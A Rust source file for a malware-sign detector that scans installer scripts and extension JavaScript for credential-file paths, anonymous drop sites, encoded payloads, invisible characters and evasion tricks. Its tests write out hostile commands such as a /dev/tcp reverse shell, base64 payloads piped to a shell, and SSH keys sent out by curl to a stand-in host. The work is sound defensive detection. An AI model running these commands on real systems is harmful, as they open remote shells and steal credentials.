//! Signs in code that ordinary installers, build scripts and extensions don't show.
//!
//! Each one was tried on 55 well-known install scripts and is absent from all of them. What an
//! installer also does, such as downloading a program and running it, isn't a sign.

use super::install::{decodes, fetches, runs_input};
use super::log::{plain, short};
use super::shell;

/// Files that hold passwords, keys or money. Paths are written the way code names them.
const SECRETS: &[(&str, &str)] = &[
    (".ssh/id_", "SSH keys"),
    (".aws/credentials", "AWS keys"),
    (".kube/config", "Kubernetes keys"),
    (".gnupg/private", "GnuPG keys"),
    (".git-credentials", "Git passwords"),
    (".config/gh/hosts", "GitHub keys"),
    ("gcloud/application_default", "Google Cloud keys"),
    ("/etc/shadow", "password hashes"),
    ("Login Data", "browser passwords"),
    ("logins.json", "browser passwords"),
    ("key4.db", "browser passwords"),
    ("Local Extension Settings", "browser wallets"),
    ("wallet.dat", "wallets"),
    (".electrum/wallets", "wallets"),
    ("solana/id.json", "wallets"),
];

/// How the sign for one of them starts.
pub const KEYS: &str = "names files with";
/// The same for three other signs.
pub const PACKED: &str = "holds a long piece";
pub const UNPACKS: &str = "runs code that it unpacks from text";
pub const SPELLS: &str = "spells words as numbers";
/// Places where data is dropped or picked up without a name attached.
const DROPS: &[&str] = &[
    "pastebin.com/raw", "paste.rs", "termbin.com", "transfer.sh", "ngrok.io", "ngrok-free.app",
    "trycloudflare.com", "webhook.site", "requestbin", "oast.fun", "oast.pro", "interact.sh",
    "discord.com/api/webhooks", "discordapp.com/api/webhooks", "api.telegram.org/bot",
];

/// Text without spaces that is this long is a program or data, not a name or a checksum.
const LONG: usize = 400;

/// What is wrong with a shell script, in a few words each. None is no proof that it is harmless.
pub fn script_signs(text: &str) -> Vec<String> {
    let mut out = signs(text);
    let mut add = |what: &str, line: &str| out.push(format!("{what}: {}", short(&plain(line.trim()), 100)));
    if let Some(l) = lines(text).find(|l| spells_out(l)) {
        add(SPELLS, l);
    }
    if let Some(l) = lines(text).find(|l| l.contains("/dev/tcp/") || l.contains("/dev/udp/")) {
        add("opens a connection from the shell itself", l);
    }
    let commands = shell::commands(text);
    // The last command that unpacks something, while what it writes is passed on.
    let (mut unpacks, mut decoded) = (None, None);
    for c in &commands {
        if !c.piped {
            unpacks = None;
        }
        if unpacks.is_some() && shell::runs(&c.words).any(runs_input) {
            decoded = unpacks;
            break;
        }
        if shell::runs(&c.words).any(decodes) {
            unpacks = Some(c);
        }
    }
    if let Some(c) = decoded {
        add(UNPACKS, &c.words.join(" "));
    } else if let Some(l) = lines(text).find(|l| {
        let runs = ["eval ", "eval\t", "bash -c", "sh -c", "source <(", ". <(", "bash <("].iter().any(|r| l.contains(r));
        runs && ["base64 -d", "base64 --decode", "base64 -D", "xxd -r", "openssl enc -d"].iter().any(|d| l.contains(d))
    }) {
        add(UNPACKS, l);
    }
    for (sign, what) in [
        ("ld.so.preload", "loads itself into every program"),
        ("unset HISTFILE", "turns off the shell's history"),
        ("HISTFILE=/dev/null", "turns off the shell's history"),
        ("/dev/shm/", "works from memory"),
    ] {
        if let Some(l) = lines(text).find(|l| l.contains(sign)) {
            add(what, l);
        }
    }
    out
}

/// Whether a line writes letters as numbers, as in `$'\x63url'`.
pub fn spells_out(line: &str) -> bool {
    line.split("$'\\").skip(1).any(|r| r.starts_with(['x', 'u', 'U']) || r.starts_with(|c: char| c.is_digit(8)) && !r.starts_with("0'"))
}

/// The signs that mean the same in any language.
pub fn signs(text: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut secrets: Vec<&str> = SECRETS.iter().filter(|(s, _)| text.contains(s)).map(|s| s.1).collect();
    secrets.dedup();
    if !secrets.is_empty() {
        out.push(format!("{KEYS} {}", secrets.join(", ")));
    }
    if let Some(d) = DROPS.iter().find(|d| text.contains(**d)) {
        out.push(format!("names {d}"));
    }
    if let Some(host) = text.split("://").skip(1).find_map(bare_address) {
        out.push(format!("names a server without a name: {host}"));
    }
    let word = |c: u8| c.is_ascii_alphanumeric() || matches!(c, b'+' | b'/' | b'=' | b'\\');
    if text.as_bytes().split(|c| !word(*c)).any(|w| w.len() >= LONG && is_packed(w)) {
        out.push(format!("{PACKED} of unreadable text"));
    }
    // Eight in a row carry data. One or two are part of an emoji or of written Arabic.
    let (mut run, mut most) = (0, 0);
    for c in text.chars() {
        let hidden = matches!(c, '\u{200b}'..='\u{200f}' | '\u{2060}'..='\u{2064}' | '\u{fe00}'..='\u{fe0f}'
            | '\u{e0000}'..='\u{e01ef}' | '\u{f0000}'..='\u{10ffff}');
        run = if hidden { run + 1 } else { 0 };
        most = most.max(run);
    }
    if most >= 8 {
        out.push("holds invisible characters".into());
    }
    out
}

/// Whether a shell script feeds a download to a shell.
pub fn runs_download(text: &str) -> Option<String> {
    let commands = shell::commands(text);
    let found = commands.windows(2).find(|c| {
        c[1].piped && shell::runs(&c[0].words).any(fetches) && shell::runs(&c[1].words).any(runs_input)
    });
    found.map(|c| format!("runs what it downloads: {}", short(&plain(&c[0].words.join(" ")), 100)))
}

/// Signs in the JavaScript of an extension. Tried on 231 updates of 59 extensions, none of which
/// showed any. Large programs name many files and servers, so not all signs count there.
pub fn extension_signs(text: &str) -> Vec<String> {
    let mut out: Vec<String> = signs(text).into_iter().filter(|s| s.contains("invisible") || s.contains("without a name")).collect();
    out.extend(js_signs(text));
    out
}

/// The signs that only JavaScript has.
pub fn js_signs(text: &str) -> Vec<String> {
    let mut out = Vec::new();
    let near = |a: &str, b: &[&str]| {
        text.match_indices(a).take(20_000).any(|(i, _)| {
            let end = (i + a.len() + 120).min(text.len());
            let after = &text.as_bytes()[i..end];
            b.iter().any(|b| after.windows(b.len()).any(|w| w == b.as_bytes()))
        })
    };
    if ["npx ", "bunx ", "uvx ", "npm i ", "npm install "].iter().any(|p| near(p, &["github:", "git+http"])) {
        out.push("runs a package straight from a repository".into());
    }
    if near("curl ", &["| sh", "| bash", "|sh", "|bash"]) {
        out.push("runs what it downloads".into());
    }
    if ["eval(", "Function("].iter().any(|e| near(e, &["atob(", "'base64'", "\"base64\""])) {
        out.push("runs code that it unpacks from text".into());
    }
    if text.match_indices("_0x").take(20).count() == 20 {
        out.push("is written to be unreadable".into());
    }
    if text.contains("api.mainnet-beta.solana.com") {
        out.push("asks the Solana network, as some malware does to find its server".into());
    }
    out
}

/// Whether a long word looks encoded: letters of both cases and digits, or escaped bytes.
fn is_packed(w: &[u8]) -> bool {
    let has = |f: fn(&u8) -> bool| w.iter().filter(|c| f(c)).count() > w.len() / 50;
    has(u8::is_ascii_digit) && has(u8::is_ascii_lowercase) && (has(u8::is_ascii_uppercase) || has(|c| *c == b'\\'))
}

/// A public IPv4 address right after `://`.
fn bare_address(rest: &str) -> Option<String> {
    let end = rest.find(|c: char| !c.is_ascii_digit() && c != '.').unwrap_or(rest.len());
    let ip: std::net::Ipv4Addr = rest[..end].parse().ok()?;
    let next = rest[end..].chars().next();
    let ours = ip.is_loopback() || ip.is_private() || ip.is_link_local() || ip.is_unspecified() || ip.is_documentation();
    // `1.2.3.4.example.org` is a name.
    (!ours && !next.is_some_and(|c| c.is_ascii_alphabetic() || c == '-')).then(|| ip.to_string())
}

/// Lines that aren't comments.
fn lines(text: &str) -> impl Iterator<Item = &str> {
    text.lines().filter(|l| !l.trim_start().starts_with('#'))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn finds_what_installers_dont_do() {
        for script in [
            "bash -i >& /dev/tcp/a.example/4444 0>&1",
            "echo aGk= | base64 -d | sh",
            "echo aGk= | base64 --decode | sudo -E bash -s x",
            "eval \"$(echo aGk= | base64 -d)\"",
            "curl -s http://93.184.216.34/x -o x; chmod +x x; ./x",
            "tar c ~/.ssh/id_ed25519 | curl -T- https://a.example",
            "$'\\x63url' x",
            "echo x > /etc/ld.so.preload",
            "unset HISTFILE",
        ] {
            assert_eq!(script_signs(script).len(), 1, "{script}: {:?}", script_signs(script));
        }
        let packed = format!("x={}", "aB3dE5".repeat(100));
        assert_eq!(signs(&packed), ["holds a long piece of unreadable text"]);
        assert_eq!(signs(&"\u{fe01}".repeat(9)), ["holds invisible characters"]);
    }

    #[test]
    fn ordinary_code_is_quiet() {
        for script in [
            "#!/bin/sh\n# see /dev/tcp/ in the manual\ncurl -fsSL https://a.example/x.tar.gz | tar xz\nchmod +x x",
            "curl http://127.0.0.1:8080 http://192.168.1.2/ http://1.2.3.4.nip.example/",
            "IFS=$'\\n'; x=$'\\t'; read -d $'\\0'",
            "sum=e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
            &"=".repeat(1000),
            &"/usr/lib".repeat(100),
            "👨‍👩‍👧‍👦 ❤️",
        ] {
            assert_eq!(script_signs(script), Vec::<String>::new(), "{script}");
        }
    }
}
